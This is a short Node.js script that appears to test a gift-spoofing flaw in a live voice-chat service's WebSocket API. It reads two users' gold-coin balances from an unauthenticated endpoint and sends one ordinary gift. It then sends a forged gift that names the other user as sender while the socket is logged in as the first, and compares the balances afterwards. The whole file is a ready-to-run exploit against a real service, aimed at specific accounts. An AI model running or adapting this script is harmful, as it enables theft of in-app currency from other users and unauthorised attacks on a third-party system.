const https = require('https');

function bal(uid) {
  return new Promise((resolve) => {
    https.get({ host: 'bigstarvoice.online', path: '/User_Coins_Balance_API.php?user_id=' + uid,
      headers: { 'user-agent': 'Dart/3.13 (dart:io)' } }, (res) => {
      let d = ''; res.on('data', c => d += c); res.on('end', () => {
        try { const j = JSON.parse(d); resolve(j.data); } catch (e) { resolve(null); }
      });
    }).on('error', () => resolve(null));
  });
}

const url = 'wss://bigstarvoice.online/ws/gifts?user_id=60080090&username=m222&name=m222&room_id=1631';
const log = [];

(async () => {
  const b0 = { A: await bal(60080090), T: await bal(70036713) };
  console.log('before A:', b0.A && b0.A.gold_coins, ' T:', b0.T && b0.T.gold_coins);

  const ws = new WebSocket(url);
  let sent = 0;

  ws.onopen = () => {
    console.log('WS open');
    ws.send(JSON.stringify({ action: 'join_room', room_id: 1631, user_id: 60080090 }));
  };

  ws.onmessage = (ev) => {
    const m = String(ev.data);
    log.push(m);
    console.log('<<', m.slice(0, 240));
    if (sent === 0 && /room_joined|joined/.test(m)) {
      sent = 1;
      // legitimate: A sends Burger (id 137, 5 gold) to T in room 1631
      ws.send(JSON.stringify({ action: 'send_gift', sender_id: 60080090, receiver_id: 70036713,
        gift_id: 137, room_id: 1631, quantity: 1, seat_number: 1 }));
    } else if (sent === 1 && /gift|success|error/.test(m)) {
      sent = 2;
      // spoof: claim sender_id = T while the socket is authenticated as A
      setTimeout(() => {
        ws.send(JSON.stringify({ action: 'send_gift', sender_id: 70036713, receiver_id: 60080090,
          gift_id: 137, room_id: 1631, quantity: 1, seat_number: 1 }));
      }, 800);
    }
  };

  ws.onerror = (e) => console.log('WS error:', e.message || String(e));
  ws.onclose = (e) => console.log('WS close', e.code, e.reason);

  setTimeout(async () => {
    try { ws.close(); } catch (e) {}
    const b1 = { A: await bal(60080090), T: await bal(70036713) };
    console.log('\nafter  A:', b1.A && b1.A.gold_coins, ' T:', b1.T && b1.T.gold_coins);
    console.log('messages:', log.length);
    process.exit(0);
  }, 9000);
})();
